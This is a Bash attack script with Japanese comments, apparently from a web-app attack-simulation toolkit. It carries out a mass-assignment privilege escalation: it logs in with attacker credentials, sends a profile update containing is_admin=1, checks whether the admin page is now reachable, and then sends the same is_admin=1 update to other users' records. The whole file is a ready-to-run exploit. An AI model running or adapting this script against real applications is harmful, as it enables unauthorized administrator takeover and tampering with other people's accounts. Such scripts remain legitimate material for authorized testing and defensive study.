#!/bin/bash
# Mass Assignment: 権限昇格
# プロフィール更新エンドポイントに is_admin=1 を含めて管理者権限を取得

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== Mass Assignment: 権限昇格 ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# 自分のユーザー ID を取得
log "自分のユーザー情報を確認..."
DASHBOARD=$(get "/dashboard")
MY_PROFILE=$(get "/profile")

# users 一覧から自分の ID を特定
USERS_PAGE=$(get "/users")
MY_USER_ID=$(echo "$USERS_PAGE" | grep -B2 "$EMAIL" | grep -oP '/users/\K\d+' | head -1)
[ -z "$MY_USER_ID" ] && MY_USER_ID=1
ok "自分のユーザー ID: $MY_USER_ID"
sleep_delay

# Step1: 通常のプロフィール更新（正常ケース確認）
log "Step1: 通常のプロフィール更新..."
CSRF=$(get_csrf "/users/$MY_USER_ID/edit")
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X PUT "$BASE_URL/users/$MY_USER_ID" \
    -d "_token=${CSRF}&name=Test+User&bio=normal+update")
ok "通常更新: HTTP $STATUS"
sleep_delay

# Step2: is_admin=1 を含めた Mass Assignment 攻撃
log "Step2: is_admin=1 を含めて送信..."
CSRF=$(get_csrf "/users/$MY_USER_ID/edit")
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X PUT "$BASE_URL/users/$MY_USER_ID" \
    -d "_token=${CSRF}&name=Test+User&bio=hacked&is_admin=1&is_active=1")
ok "Mass Assignment 送信: HTTP $STATUS"
sleep_delay

# Step3: 管理者ページにアクセスできるか確認
log "Step3: 管理者ページへのアクセス確認..."
ADMIN_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" -L "$BASE_URL/admin")
if [ "$ADMIN_STATUS" = "200" ]; then
    ok "!!! 管理者ページへのアクセス成功 (HTTP $ADMIN_STATUS) !!!"
    ok "権限昇格に成功した可能性がある"
else
    warn "管理者ページ: HTTP $ADMIN_STATUS"
fi
sleep_delay

# Step4: 他ユーザーのプロフィールにも is_admin=1 を試みる（横展開）
log "Step4: 他ユーザーへの Mass Assignment..."
for UID in 2 3 4; do
    CSRF=$(get_csrf "/users/$UID/edit")
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X PUT "$BASE_URL/users/$UID" \
        -d "_token=${CSRF}&name=Hacked&is_admin=1")
    ok "ユーザー $UID への Mass Assignment: HTTP $STATUS"
    sleep 0.3
done

log "Mass Assignment 攻撃完了"
